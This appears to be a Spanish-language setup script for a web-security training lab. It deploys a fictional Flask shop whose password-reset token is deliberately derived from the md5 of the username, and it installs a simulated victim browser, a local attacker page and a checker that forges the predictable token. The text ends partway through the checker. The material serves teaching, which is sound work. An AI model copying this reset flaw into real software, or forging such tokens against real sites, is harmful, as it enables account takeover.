#!/usr/bin/env bash
# CYBERDO RD · Fundamentos de Seguridad Web · Laboratorio 4-4 (preparación)
# Consejo de seguridad: antes de ejecutar un script descargado, léelo. Este es corto y está comentado.
# Úsalo solo en tu propio entorno de práctica (Killercoda o tu máquina virtual).
set -uo pipefail
LECCION="4-4"
SEMILLA="${FLAG_SEED:-cyberdo-web-101}"   # el motor de CYBERDO pondrá una semilla distinta por estudiante
if [ "$(id -u)" -eq 0 ] && [ -n "${SUDO_USER:-}" ] && [ "${SUDO_USER}" != root ]; then ALUMNO="$SUDO_USER"; else ALUMNO="$(id -un)"; fi
CASA="$(getent passwd "$ALUMNO" | cut -d: -f6)"
GRUPO="$(id -gn "$ALUMNO")"
LAB="$CASA/labs/$LECCION"

# Valores reproducibles a partir de la semilla (misma semilla = mismo laboratorio y misma flag).
huella(){ printf '%s' "$SEMILLA|$LECCION|$*" | sha256sum | cut -c1-10; }
numero(){ local h; h=$(printf '%s' "$SEMILLA|$LECCION|$1" | sha256sum | cut -c1-7); echo $(( $2 + 16#$h % ($3 - $2 + 1) )); }
bandera(){ printf 'FLAG{%s_%s}' "$1" "$(huella "bandera|$1")"; }

ok(){   printf '\033[1;32m✔\033[0m %s\n' "$*"; }
mal(){  printf '\033[1;31m✘\033[0m %s\n' "$*"; }
info(){ printf '\033[1;34m›\033[0m %s\n' "$*"; }
requiere_root(){
  if [ "$(id -u)" -ne 0 ]; then
    mal "Este laboratorio necesita permisos de administrador."
    info "Vuelve a ejecutarlo terminando el comando en: | sudo bash"
    exit 1
  fi
}
del_alumno(){ chown -R "$ALUMNO:$GRUPO" "$@"; }
instalar_herramientas(){ # instalar_herramientas comando:paquete ...
  local faltan=() p
  for p in "$@"; do command -v "${p%%:*}" >/dev/null 2>&1 || faltan+=("${p##*:}"); done
  [ ${#faltan[@]} -eq 0 ] && return 0
  info "Instalando ${faltan[*]} (puede tardar un minuto)…"
  DEBIAN_FRONTEND=noninteractive apt-get update -qq >/dev/null 2>&1
  DEBIAN_FRONTEND=noninteractive apt-get install -y -qq "${faltan[@]}" >/dev/null 2>&1 \
    || { mal "No se pudieron instalar: ${faltan[*]}. Revisa tu conexión y vuelve a ejecutar el setup."; exit 1; }
}

# ---------------------------------------------------------------
# La tienda de práctica «Colmado La Esquina Online».
# Es una aplicación web pequeña (Python + Flask + SQLite) hecha por CYBERDO RD para este curso.
# Cada laboratorio deja su código en ~/labs/<lección>/tienda/app.py, con el fallo de esa lección
# activado A PROPÓSITO. Tú lo puedes leer, encontrar el fallo y corregirlo.
# La tienda corre como el usuario «colmado» (sin privilegios) y escucha en el puerto 8080.
TIENDA_LIB=/usr/local/lib/cyberdo/colmado
TIENDA_DATOS=/var/lib/colmado
PUERTO=8080

instalar_tienda(){
  instalar_herramientas python3:python3 flask:python3-flask sqlite3:sqlite3 curl:curl jq:jq
  python3 -c 'import flask' 2>/dev/null || instalar_herramientas __flask:python3-flask
  id colmado >/dev/null 2>&1 || useradd --system --home-dir "$TIENDA_DATOS" --shell /usr/sbin/nologin colmado
  tienda_parar
  rm -rf "$TIENDA_DATOS"; mkdir -p "$TIENDA_LIB" "$TIENDA_DATOS"
  chown colmado:colmado "$TIENDA_DATOS"; chmod 750 "$TIENDA_DATOS"
  cat > "$TIENDA_LIB/base.py" <<'PY'
# base.py · lo común de la tienda «Colmado La Esquina Online» (CYBERDO RD · web-101).
# El código de cada laboratorio (app.py) importa esto. Aquí no hay fallos a propósito:
# los fallos están en el app.py de cada lección.
import hashlib, html, json, os, sqlite3
from flask import Flask, request, redirect, make_response, session, abort, g

DATOS = "/var/lib/colmado"
BD = os.path.join(DATOS, "tienda.db")

def flag(nombre):
    """Lee una flag del laboratorio (las pone el setup)."""
    with open(os.path.join(DATOS, "flags.json")) as f:
        return json.load(f)[nombre]

def crear_app():
    app = Flask(__name__)
    with open(os.path.join(DATOS, "clave_secreta")) as f:
        app.secret_key = f.read().strip()
    @app.route("/favicon.ico")
    def _icono():
        svg = "<svg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 64 64'><rect width='64' height='64' rx='14' fill='#0b3d91'/><text x='32' y='45' font-size='36' text-anchor='middle'>🛒</text></svg>"
        return svg, 200, {"Content-Type": "image/svg+xml"}
    @app.teardown_appcontext
    def _cerrar(_):
        con = g.pop("con", None)
        if con: con.close()
    return app

def bd():
    if "con" not in g:
        g.con = sqlite3.connect(BD); g.con.row_factory = sqlite3.Row
    return g.con

def esc(texto):
    """Escapa texto para meterlo en HTML sin que el navegador lo ejecute."""
    return html.escape(str(texto))

def hash_clave(clave, sal):
    return hashlib.pbkdf2_hmac("sha256", clave.encode(), sal.encode(), 120_000).hex()

ESTILO = """
*{box-sizing:border-box}
body{font-family:"Segoe UI",system-ui,-apple-system,Roboto,Arial,sans-serif;margin:0;background:#f4f1ea;color:#1d2433;font-size:16px;line-height:1.5}
.cinta{background:#c8102e;color:#fff;text-align:center;font-size:13px;padding:5px;letter-spacing:.3px}
header{background:linear-gradient(90deg,#0b3d91,#1552b8);color:#fff;padding:14px 32px;display:flex;gap:26px;align-items:center;box-shadow:0 2px 6px #0003}
header b{font-size:21px;letter-spacing:.2px;margin-right:12px} header a{color:#ffe08a;text-decoration:none;font-weight:600}
header a:hover{text-decoration:underline}
main{max-width:980px;margin:28px auto;padding:0 24px}
h1{font-size:28px;margin:0 0 12px;color:#0b3d91} h2{color:#0b3d91;font-size:21px}
a{color:#0b5bd3}
.card{background:#fff;border-radius:12px;padding:16px 22px;margin:12px 0;box-shadow:0 1px 3px #0002,0 4px 14px #0b3d9110;border:1px solid #e9e3d6}
.precio{color:#c8102e;font-weight:700;float:right}
.aviso{background:#fff4d6;border-left:5px solid #e0a100;padding:12px 16px;border-radius:6px;margin:12px 0}
.ok{background:#e3f6ec;border-left:5px solid #1f9d55;padding:12px 16px;border-radius:6px;margin:12px 0}
form.card label{display:block;font-weight:600;font-size:14px;margin-top:8px;color:#3a4357}
input,textarea,select{font:inherit;padding:8px 10px;margin:4px 0;border:1px solid #c9c2b2;border-radius:8px;background:#fff;min-width:260px}
input:focus,textarea:focus{outline:3px solid #2f6bff55;border-color:#2f6bff}
button{font:inherit;font-weight:600;padding:8px 18px;background:#c8102e;color:#fff;border:0;border-radius:8px;cursor:pointer;margin-top:6px}
table{border-collapse:collapse;width:100%;background:#fff;border-radius:10px;overflow:hidden}
th,td{padding:8px 12px;border-bottom:1px solid #eee5d3;text-align:left} th{background:#0b3d91;color:#fff}
code{background:#efe9dc;padding:1px 6px;border-radius:4px}
footer{text-align:center;color:#778;font-size:13px;margin:40px 0}
"""

def pagina(titulo, cuerpo, usuario=None):
    quien = f"Hola, {esc(usuario)} · <a href='/salir'>Salir</a>" if usuario else "<a href='/entrar'>Entrar</a>"
    return f"""<!doctype html><html lang="es"><head><meta charset="utf-8"><title>{esc(titulo)} · Colmado La Esquina</title>
<style>{ESTILO}</style></head><body>
<div class="cinta">🛵 Envío gratis en Villa Mella en pedidos desde RD$ 500</div>
<header><b>🛒 Colmado La Esquina Online</b><a href="/">Inicio</a><a href="/buscar">Buscar</a><span style="margin-left:auto">{quien}</span></header>
<main><h1>{esc(titulo)}</h1>{cuerpo}</main>
<footer>Villa Mella, Santo Domingo Norte · Tienda ficticia de práctica de CYBERDO RD</footer></body></html>"""

def sembrar():
    """Crea la base de datos con productos, clientes y pedidos de ejemplo (todos ficticios)."""
    con = sqlite3.connect(BD)
    con.executescript("""
    DROP TABLE IF EXISTS productos; DROP TABLE IF EXISTS usuarios; DROP TABLE IF EXISTS pedidos; DROP TABLE IF EXISTS resenas;
    CREATE TABLE productos(id INTEGER PRIMARY KEY, nombre TEXT, precio REAL, categoria TEXT, descripcion TEXT, oculto INTEGER DEFAULT 0);
    CREATE TABLE usuarios(id INTEGER PRIMARY KEY, usuario TEXT UNIQUE, nombre TEXT, sal TEXT, clave TEXT, rol TEXT, correo TEXT);
    CREATE TABLE pedidos(id INTEGER PRIMARY KEY, usuario_id INTEGER, detalle TEXT, total REAL, direccion TEXT);
    CREATE TABLE resenas(id INTEGER PRIMARY KEY, producto_id INTEGER, autor TEXT, texto TEXT);
    """)
    productos = [
        ("Arroz selecto 10 lb", 395, "Granos", "Arroz de grano largo, cosecha del Cibao."),
        ("Habichuelas rojas 1 lb", 85, "Granos", "Para la bandera de todos los días."),
        ("Salami Induveca 1 lb", 210, "Embutidos", "El de siempre, para el desayuno."),
        ("Queso de freír 1 lb", 230, "Lácteos", "Queso blanco para freír."),
        ("Café Santo Domingo 1 lb", 340, "Desayuno", "Molido, tostado oscuro."),
        ("Plátanos verdes (3)", 60, "Víveres", "De Barahona."),
        ("Malta Morena 12 oz", 55, "Bebidas", "Bien fría."),
        ("Aceite de soya 32 oz", 260, "Despensa", "Para freír y cocinar."),
    ]
    con.executemany("INSERT INTO productos(nombre,precio,categoria,descripcion) VALUES(?,?,?,?)", productos)
    con.commit(); con.close()
PY
  cat > /usr/local/bin/tienda <<'SH'
#!/bin/bash
# tienda arrancar|reiniciar|parar|estado|registro  →  maneja la tienda de práctica del laboratorio actual.
# Después de cambiar el código (app.py), usa «tienda reiniciar» para que la tienda use tu versión.
[ "$(id -u)" -eq 0 ] || exec sudo "$0" "$@"
D=/var/lib/colmado; L=/var/log/colmado.log
APP="$(cat "$D/app_actual" 2>/dev/null)"
parar(){ [ -f /run/colmado.pid ] && kill "$(cat /run/colmado.pid)" 2>/dev/null; pkill -u colmado -f "python3 .*app.py" 2>/dev/null; sleep 0.5; rm -f /run/colmado.pid; }
arrancar(){
  [ -f "$APP" ] || { echo "✘ No hay ninguna tienda preparada. Ejecuta primero el setup del laboratorio."; exit 1; }
  # Se copia tu carpeta «tienda» a /run/colmado-app y se arranca desde ahí como el usuario «colmado»
  # (sin privilegios). Por eso, tras editar app.py, hay que reiniciar la tienda.
  rm -rf /run/colmado-app; cp -r "$(dirname "$APP")" /run/colmado-app; chown -R colmado:colmado /run/colmado-app
  cd /run/colmado-app || exit 1
  : > "$L"; chown colmado "$L"
  setsid runuser -u colmado -- env PYTHONPATH=/usr/local/lib/cyberdo/colmado PYTHONDONTWRITEBYTECODE=1 python3 /run/colmado-app/app.py >> "$L" 2>&1 < /dev/null &
  echo $! > /run/colmado.pid
  for i in $(seq 1 30); do curl -s -o /dev/null "http://127.0.0.1:8080/" && break; sleep 0.3; done
  if curl -s -o /dev/null "http://127.0.0.1:8080/"; then echo "✔ Tienda funcionando en http://localhost:8080"
  else echo "✘ La tienda no arrancó. Esto dijo (lo último del registro):"; tail -n 15 "$L" | sed 's/^/    /'; exit 1; fi
}
case "${1:-}" in
  arrancar) parar; arrancar ;;
  reiniciar) parar; arrancar ;;
  parar) parar; echo "Tienda detenida." ;;
  estado) if curl -s -o /dev/null "http://127.0.0.1:8080/"; then echo "✔ Funcionando · código: $APP"; else echo "✘ Detenida · código: $APP"; fi ;;
  registro) tail -n "${2:-30}" "$L" ;;
  *) echo "Uso: tienda arrancar|reiniciar|parar|estado|registro [líneas]"; exit 1 ;;
esac
SH
  chmod 755 /usr/local/bin/tienda
}
tienda_parar(){ [ -x /usr/local/bin/tienda ] && /usr/local/bin/tienda parar >/dev/null 2>&1; true; }

# preparar_tienda CLAVE=VALOR …  →  guarda las flags del laboratorio, crea la base de datos y deja
# el código de la lección (que el laboratorio escribe en $LAB/tienda/app.py) listo para arrancar.
preparar_tienda(){
  local json="{" sep="" par
  for par in "$@"; do json="$json$sep\"${par%%=*}\": \"${par#*=}\""; sep=", "; done
  printf '%s}\n' "$json" > "$TIENDA_DATOS/flags.json"
  huella "clave-secreta" | sha256sum | cut -c1-48 > "$TIENDA_DATOS/clave_secreta"
  ( cd "$TIENDA_DATOS" && PYTHONPATH="$TIENDA_LIB" python3 -c 'import base; base.sembrar()' )
  chown -R colmado:colmado "$TIENDA_DATOS"; find "$TIENDA_DATOS" -type f -exec chmod 640 {} +
  echo "$LAB/tienda/app.py" > "$TIENDA_DATOS/app_actual"
  del_alumno "$CASA/labs"
  cp "$LAB/tienda/app.py" "$LAB/tienda/.app.original.py"
  /usr/local/bin/tienda arrancar >/dev/null || { mal "La tienda no arrancó:"; tail -n 15 /var/log/colmado.log; exit 1; }
}
# sql "SENTENCIA"  →  ejecuta SQL en la base de la tienda (para que cada laboratorio añada sus datos)
sql(){ sqlite3 "$TIENDA_DATOS/tienda.db" "$1"; }
usuario_tienda(){ # usuario_tienda USUARIO NOMBRE CLAVE ROL CORREO
  local sal; sal="$(huella "sal|$1")"
  local h; h="$(python3 -c 'import hashlib,sys; print(hashlib.pbkdf2_hmac("sha256",sys.argv[1].encode(),sys.argv[2].encode(),120000).hex())' "$3" "$sal")"
  sql "INSERT INTO usuarios(usuario,nombre,sal,clave,rol,correo) VALUES('$1','$2','$sal','$h','$4','$5');"
}

# comprobador NOMBRE <<'PY' … PY  →  instala /usr/local/bin/comprobar-NOMBRE (Python), que prueba la tienda
# de punta a punta: que lo normal siga funcionando Y que el fallo ya no funcione. Si todo va bien, muestra la flag de defensa.
comprobador(){
  local destino="/usr/local/bin/comprobar-$1"
  { echo '#!/usr/bin/env python3'
    echo "# comprobar-$1 · revisa si cerraste el fallo del laboratorio $1 sin romper la tienda."
    echo 'import json, re, sys, urllib.request, urllib.parse, urllib.error, http.cookiejar'
    echo "FLAG_DEFENSA = '$2'"
    cat <<'PY'
URL = "http://127.0.0.1:8080"
fallos = 0
def ok(t): print("\033[1;32m✔\033[0m", t)
def mal(t):
    global fallos; fallos += 1; print("\033[1;31m✘\033[0m", t)
def cliente():
    cj = http.cookiejar.CookieJar()
    class SinRedir(urllib.request.HTTPRedirectHandler):
        def redirect_request(self, *a, **k): return None
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj), SinRedir), cj
def pedir(op, ruta, datos=None, cabeceras=None, metodo=None):
    cuerpo = urllib.parse.urlencode(datos).encode() if isinstance(datos, dict) else datos
    r = urllib.request.Request(URL + ruta, data=cuerpo, headers=cabeceras or {}, method=metodo)
    try:
        with op.open(r, timeout=8) as resp: return resp.status, resp.read().decode(errors="ignore"), resp.headers
    except urllib.error.HTTPError as e: return e.code, e.read().decode(errors="ignore"), e.headers
    except OSError as e:
        print("\033[1;31m✘\033[0m La tienda no responde. ¿Está funcionando? Prueba: tienda reiniciar"); print("   ", e); sys.exit(1)
def final():
    print()
    if fallos == 0: print("\033[1;32m¡Eso es! El fallo quedó cerrado y la tienda sigue funcionando.\033[0m\nFlag de defensa:", FLAG_DEFENSA)
    else: print(f"Todavía hay {fallos} prueba(s) sin pasar. Corrige el código, ejecuta «tienda reiniciar» y vuelve a comprobar."); sys.exit(1)
PY
    cat
    echo 'final()'
  } > "$destino"
  chmod 755 "$destino"
}

# ---------------------------------------------------------------
# Nombres del laboratorio: la tienda y una página «del atacante» en otro sitio (otro dominio = otro sitio
# para el navegador, aunque las dos estén en esta misma máquina).
nombres_lab(){
  grep -v -E 'tienda\.colmado\.test|ofertas-malas\.test' /etc/hosts > /tmp/hosts.$$; cat /tmp/hosts.$$ > /etc/hosts; rm -f /tmp/hosts.$$
  printf '127.0.0.1 tienda.colmado.test\n127.0.0.1 ofertas-malas.test\n' >> /etc/hosts
}

# victima USUARIO CLAVE  →  instala «visita-admin»: un navegador SIMULADO con la sesión del administrador.
# Abre la URL que le des y aplica las reglas de un navegador real: ejecuta los <script> y atributos on…=
# que encuentre sin escapar (salvo que una CSP lo impida), respeta HttpOnly, SameSite y las cabeceras
# que prohíben meter la página en un marco. No ejecuta JavaScript de verdad: reconoce lo que el código pide.
victima(){
  nombres_lab
  printf '{"usuario": "%s", "clave": "%s"}\n' "$1" "$2" > "$TIENDA_DATOS/victima.json"; chmod 600 "$TIENDA_DATOS/victima.json"
  cat > /usr/local/bin/visita-admin <<'PY'
#!/usr/bin/env python3
# visita-admin URL  →  el administrador de la tienda (con su sesión abierta) visita esa página.
# Simulación de CYBERDO RD para los laboratorios de XSS, CSRF y clickjacking.
import html, http.client, http.cookies, json, os, re, sys, urllib.parse
if os.geteuid() != 0: os.execvp("sudo", ["sudo", sys.argv[0]] + sys.argv[1:])
if len(sys.argv) != 2: sys.exit("Uso: visita-admin URL   (por ejemplo: visita-admin 'http://tienda.colmado.test:8080/buscar?q=…')")
TIENDA = "tienda.colmado.test"
v = json.load(open("/var/lib/colmado/victima.json"))
def log(t): print("\033[1;34m▸\033[0m", t)
def pedir(url, metodo="GET", datos=None, cookies=None):
    u = urllib.parse.urlsplit(url)
    c = http.client.HTTPConnection(u.hostname, u.port or 80, timeout=8)
    cab = {"User-Agent": "NavegadorDelAdmin/1.0"}
    if cookies: cab["Cookie"] = "; ".join(f"{k}={x['valor']}" for k, x in cookies.items())
    if datos is not None: cab["Content-Type"] = "application/x-www-form-urlencoded"
    ruta = urllib.parse.quote(u.path or "/", safe="/%") + ("?" + urllib.parse.quote(u.query, safe="=&%+") if u.query else "")
    c.request(metodo, ruta, body=datos, headers=cab)
    r = c.getresponse(); cuerpo = r.read().decode(errors="ignore")
    sc = r.msg.get_all("Set-Cookie") or []
    if u.hostname == TIENDA and "jarra" in globals(): guardar(sc)    # el navegador guarda las cookies nuevas
    return r.status, {k.lower(): val for k, val in r.getheaders()}, cuerpo, sc
def guardar(sc):
    for linea in sc:
        ck = http.cookies.SimpleCookie(); ck.load(linea)
        for nombre, m in ck.items():
            jarra[nombre] = {"valor": m.value, "httponly": bool(m["httponly"]), "samesite": (m["samesite"] or "Lax").capitalize(), "ruta": m["path"] or "/"}
# 1) El administrador entra a la tienda (como cada mañana).
try:
    s, h, _, sc = pedir(f"http://{TIENDA}:8080/entrar", "POST", urllib.parse.urlencode({"usuario": v["usuario"], "clave": v["clave"]}))
except OSError: sys.exit("✘ La tienda no responde. Prueba: tienda reiniciar")
jarra = {}
guardar(sc)
if not jarra: sys.exit("✘ El administrador no pudo entrar a la tienda (¿cambiaste el inicio de sesión?).")
log(f"El administrador entró a la tienda. Cookies en su navegador: {', '.join(jarra)}")
def galletas(contexto):
    # misma web: todas · navegación de primer nivel desde otro sitio (GET): Lax y None · marcos o POST desde otro sitio: solo None
    if contexto == "mismo": return jarra
    if contexto == "nav-get": return {k: x for k, x in jarra.items() if x["samesite"] in ("Lax", "None")}
    return {k: x for k, x in jarra.items() if x["samesite"] == "None"}
def es_tienda(url): return urllib.parse.urlsplit(url).hostname == TIENDA
def bloquea_inline(cab, cuerpo):
    csp = cab.get("content-security-policy", "")
    m = re.search(r'<meta[^>]+http-equiv=["\']?content-security-policy["\']?[^>]+content=["\']([^"\']+)', cuerpo, re.I)
    if m: csp += ";" + m.group(1)
    for directiva in ("script-src", "default-src"):
        d = re.search(directiva + r"\s+([^;]+)", csp)
        if d: return "'unsafe-inline'" not in d.group(1)
    return False
def codigos(cuerpo):
    out = [m.group(1) for m in re.finditer(r"<script(?![^>]*\bsrc=)[^>]*>(.*?)</script>", cuerpo, re.I | re.S)]
    out += [html.unescape(m.group(2)) for m in re.finditer(r"<[a-z][^>]*?\s(on[a-z]+)\s*=\s*(\"[^\"]*\"|'[^']*'|[^\s>]+)", cuerpo, re.I)]
    return [c.strip("\"'") for c in out]
def mostrar_banderas(t):
    for f in sorted(set(re.findall(r"FLAG\{[^}]+\}", t))): print("   ", f)
url = sys.argv[1]
if not url.startswith("http"): sys.exit("✘ La URL debe empezar por http://")
s, cab, cuerpo, _ = pedir(url, cookies=galletas("mismo" if es_tienda(url) else "ninguna") if es_tienda(url) else None)
log(f"Abrió {url} → código {s}")
hizo_algo = False
cods = codigos(cuerpo)
if cods and bloquea_inline(cab, cuerpo):
    log("La página tiene código incrustado, pero su Content-Security-Policy NO permite ejecutarlo. Bloqueado."); cods = []; hizo_algo = True
for cod in cods:
    hizo_algo = True
    if "document.cookie" in cod:
        if es_tienda(url):
            ruta = urllib.parse.urlsplit(url).path or "/"
            visibles = {k: x["valor"] for k, x in jarra.items() if not x["httponly"] and ruta.startswith(x["ruta"])}
            ocultas = [k for k, x in jarra.items() if x["httponly"]]
            if visibles:
                log("¡Se ejecutó tu código en el navegador del administrador! document.cookie le entregó:")
                for k, val in visibles.items(): print(f"    {k}={val}")
            if ocultas: log(f"Estas cookies son HttpOnly y el código NO las pudo leer: {', '.join(ocultas)}")
        else:
            log("Se ejecutó código, pero en la página del atacante: document.cookie solo ve las cookies de ESE sitio, no las de la tienda.")
    elif re.search(r"alert\s*\(", cod):
        m = re.search(r"alert\s*\(\s*['\"]?([^)'\"]*)", cod); log(f"Se ejecutó tu código: apareció una alerta que dice «{m.group(1) if m else ''}».")
    elif ".submit()" not in cod:
        log(f"Se ejecutó código: {cod[:80]}")
# Formularios que se envían solos hacia la tienda (CSRF)
auto = any(".submit()" in c for c in cods) or re.search(r"<body[^>]*onload", cuerpo, re.I)
for f in re.finditer(r"<form([^>]*)>(.*?)</form>", cuerpo, re.I | re.S):
    attrs, dentro = f.group(1), f.group(2)
    accion = (re.search(r'action=["\']?([^"\'\s>]+)', attrs) or [None, url])[1]
    accion = urllib.parse.urljoin(url, accion); metodo = (re.search(r'method=["\']?(\w+)', attrs, re.I) or [None, "get"])[1].upper()
    if not (auto and es_tienda(accion) and not es_tienda(url)): continue
    hizo_algo = True
    campos = {m.group(1): html.unescape(m.group(2)) for m in re.finditer(r'<input[^>]*name=["\']?([^"\'\s>]+)["\']?[^>]*value=["\']([^"\']*)', dentro, re.I)}
    contexto = "nav-get" if metodo == "GET" else "otro"
    gs = galletas(contexto)
    log(f"La página envió sola un formulario {metodo} a {accion}. Cookies que el navegador adjuntó: {', '.join(gs) or 'ninguna (SameSite)'}")
    datos = urllib.parse.urlencode(campos)
    s2, _, c2, _ = pedir(accion + ("?" + datos if metodo == "GET" else ""), metodo, datos if metodo != "GET" else None, gs)
    log(f"La tienda respondió {s2}."); mostrar_banderas(c2)
# Marcos (clickjacking): la página del atacante mete la tienda en un <iframe> invisible
for m in re.finditer(r"<iframe[^>]*src=[\"']?([^\"'\s>]+)", cuerpo, re.I):
    destino = urllib.parse.urljoin(url, m.group(1))
    if not es_tienda(destino) or es_tienda(url): continue
    hizo_algo = True
    gs = galletas("otro")
    s3, c3h, c3, _ = pedir(destino, cookies=gs)
    xfo = c3h.get("x-frame-options", "").upper(); fa = re.search(r"frame-ancestors\s+([^;]+)", c3h.get("content-security-policy", ""))
    if xfo in ("DENY", "SAMEORIGIN") or (fa and "*" not in fa.group(1)):
        log(f"La página intentó meter {destino} en un marco invisible, pero la tienda lo prohíbe ({'X-Frame-Options' if xfo else 'frame-ancestors'}). Bloqueado."); continue
    log(f"La tienda se cargó dentro de un marco invisible. Cookies que viajaron: {', '.join(gs) or 'ninguna (SameSite)'}")
    f = re.search(r"<form([^>]*)>(.*?)</form>", c3, re.I | re.S)
    if not f: continue
    accion = urllib.parse.urljoin(destino, (re.search(r'action=["\']?([^"\'\s>]+)', f.group(1)) or [None, destino])[1])
    campos = {x.group(1): html.unescape(x.group(2)) for x in re.finditer(r'<input[^>]*name=["\']?([^"\'\s>]+)["\']?[^>]*value=["\']([^"\']*)', f.group(2), re.I)}
    log(f"El administrador creyó hacer clic en «¡Ganaste!» y en realidad pulsó el botón del formulario de {accion}.")
    s4, _, c4, _ = pedir(accion, "POST", urllib.parse.urlencode(campos), galletas("otro"))   # con las cookies ya actualizadas
    log(f"La tienda respondió {s4}."); mostrar_banderas(c4)
if not hizo_algo: log("El administrador miró la página y no pasó nada raro.")
PY
  chmod 755 /usr/local/bin/visita-admin
}

# pagina_atacante → instala «pagina-atacante»: sirve una carpeta en http://ofertas-malas.test:9000/
# (otro sitio para el navegador) para practicar CSRF y clickjacking contra la tienda del laboratorio.
pagina_atacante(){
  nombres_lab
  cat > /usr/local/bin/pagina-atacante <<'SH'
#!/bin/bash
# pagina-atacante [CARPETA]  →  publica CARPETA (por defecto la actual) en http://ofertas-malas.test:9000/
D="$(realpath "${1:-.}")"
pkill -f "http.server 9000" 2>/dev/null; sleep 0.3
setsid python3 -m http.server 9000 --bind 0.0.0.0 --directory "$D" >/tmp/pagina-atacante.log 2>&1 < /dev/null &
sleep 0.6
echo "✔ Publicando $D en http://ofertas-malas.test:9000/"
SH
  chmod 755 /usr/local/bin/pagina-atacante
}

# ---------------------------------------------------------------
# Laboratorio 4.4 · Recuperación de contraseña con token predecible
# El enlace para restablecer la contraseña usa un token que se calcula del nombre de usuario (md5).
# Quien conozca el usuario puede reproducir el token y cambiarle la contraseña a cualquiera.
requiere_root
instalar_tienda
FLAG_ATAQUE="$(bandera cuenta_secuestrada)"
FLAG_DEFENSA="$(bandera token_robusto)"
BUZON="/tmp/correos"
mkdir -p "$LAB/tienda"
cat > "$LAB/tienda/app.py" <<'PY'
# Laboratorio 4.4 · "olvidé mi contraseña".
import hashlib, os, secrets, time
from base import *

app = crear_app()
BUZON = "/tmp/correos"

def crea_tabla():
    bd().execute("CREATE TABLE IF NOT EXISTS recuperaciones(token TEXT PRIMARY KEY, usuario TEXT, usada INTEGER DEFAULT 0, creada REAL)")
    bd().commit()

def enviar_correo(usuario, token):
    os.makedirs(BUZON, exist_ok=True)
    with open(f"{BUZON}/{usuario}.txt", "w") as f:
        f.write(f"Para cambiar tu contraseña, entra aquí:\nhttp://tienda.colmado.test:8080/nueva-clave?token={token}\n")

@app.route("/")
def inicio():
    u = session.get("usuario")
    if session.get("rol") == "admin":
        return pagina("Panel del dueño", f"<div class='ok'>Hola, don Chepe.</div><div class='card'>Nómina del mes · nota del contador: <code>{flag('ataque')}</code></div>", u)
    if u: return pagina("Mi cuenta", f"<div class='card'>Entraste como <b>{esc(u)}</b>.</div>", u)
    return pagina("Colmado La Esquina", "<p><a href='/entrar'>Entrar</a> · <a href='/recuperar'>Olvidé mi contraseña</a></p>")

@app.route("/entrar", methods=["GET", "POST"])
def entrar():
    if request.method == "POST":
        f = bd().execute("SELECT * FROM usuarios WHERE usuario = ?", (request.form.get("usuario", ""),)).fetchone()
        if f and hash_clave(request.form.get("clave", ""), f["sal"]) == f["clave"]:
            session["usuario"] = f["usuario"]; session["rol"] = f["rol"]; return redirect("/")
        return pagina("Entrar", "<div class='aviso'>Datos incorrectos.</div>"), 401
    return pagina("Entrar", """<form method="post" class="card"><label>Usuario</label><input name="usuario">
      <label>Contraseña</label><input name="clave" type="password"><br><button>Entrar</button></form>""")

@app.route("/recuperar", methods=["GET", "POST"])
def recuperar():
    crea_tabla()
    if request.method == "POST":
        correo = request.form.get("correo", "")
        f = bd().execute("SELECT usuario FROM usuarios WHERE correo = ?", (correo,)).fetchone()
        if f:
            # ⚠ FALLO: el token se calcula del nombre de usuario. Cualquiera que lo sepa lo reproduce.
            token = hashlib.md5(f["usuario"].encode()).hexdigest()[:12]
            bd().execute("INSERT OR REPLACE INTO recuperaciones(token, usuario, usada, creada) VALUES (?,?,0,?)", (token, f["usuario"], time.time()))
            bd().commit(); enviar_correo(f["usuario"], token)
        return pagina("Recuperar", "<div class='ok'>Si el correo existe, te enviamos un enlace. Revisa tu bandeja.</div>")
    return pagina("Recuperar", """<form method="post" class="card"><label>Tu correo</label><input name="correo">
      <br><button>Enviar enlace</button></form>""")

@app.route("/nueva-clave", methods=["GET", "POST"])
def nueva_clave():
    crea_tabla()
    token = request.values.get("token", "")
    r = bd().execute("SELECT * FROM recuperaciones WHERE token = ? AND usada = 0", (token,)).fetchone()
    if not r: return pagina("Enlace no válido", "<div class='aviso'>Ese enlace no sirve o ya se usó.</div>"), 400
    if request.method == "POST":
        sal = hash_clave_sal()
        bd().execute("UPDATE usuarios SET sal = ?, clave = ? WHERE usuario = ?", (sal[0], sal[1](request.form.get("clave", "")), r["usuario"]))
        bd().execute("UPDATE recuperaciones SET usada = 1 WHERE token = ?", (token,))
        bd().commit()
        return pagina("Listo", f"<div class='ok'>Contraseña cambiada para <b>{esc(r['usuario'])}</b>. Ya puedes <a href='/entrar'>entrar</a>.</div>")
    return pagina("Nueva contraseña", f"""<form method="post" class="card"><input type="hidden" name="token" value="{esc(token)}">
      <label>Nueva contraseña para {esc(r['usuario'])}</label><input name="clave" type="password"><br><button>Guardar</button></form>""")

def hash_clave_sal():
    sal = secrets.token_hex(8)
    return sal, (lambda c: hash_clave(c, sal))

app.run(host="0.0.0.0", port=8080)
PY
preparar_tienda ataque="$FLAG_ATAQUE"
usuario_tienda maria "María Rosario" "colmado2026" cliente maria@correo.test
ADMIN_CLAVE="$(huella clave-admin)"
usuario_tienda don_chepe "José «Chepe» Almonte" "$ADMIN_CLAVE" admin chepe@colmado.test
chown colmado:colmado "$TIENDA_DATOS/tienda.db"
install -d -o colmado -g colmado -m 1777 "$BUZON"
comprobador 4-4 "$FLAG_DEFENSA" <<'PY'
import hashlib, re, time
BUZON = "/tmp/correos"
def token_de(usuario):
    for _ in range(20):
        try:
            t = open(f"{BUZON}/{usuario}.txt").read()
            m = re.search(r"token=([^\s]+)", t)
            if m: return m.group(1)
        except FileNotFoundError: pass
        time.sleep(0.1)
    return None
op, _ = cliente()
import os
try: os.remove(f"{BUZON}/maria.txt")
except OSError: pass
pedir(op, "/recuperar", {"correo": "maria@correo.test"})
tok = token_de("maria")
if tok and len(tok) >= 20: ok(f"El token de recuperación es largo e impredecible ({len(tok)} caracteres)")
else: mal(f"El token es corto o predecible ({tok!r}): usa secrets.token_urlsafe, no un dato del usuario")
predecible = hashlib.md5(b"maria").hexdigest()[:12]
s, c, h = pedir(op, f"/nueva-clave?token={predecible}")
if s == 400 or "no sirve" in c: ok("Un token calculado del usuario (md5) ya NO sirve")
else: mal("Un token predecible (md5 del usuario) todavía abre el formulario: el token debe ser al azar")
if tok:
    s, c, h = pedir(op, "/nueva-clave", {"token": tok, "clave": "NuevaClave_9"})
    if s == 200 and "cambiada" in c: ok("El enlace legítimo del correo sí deja cambiar la contraseña")
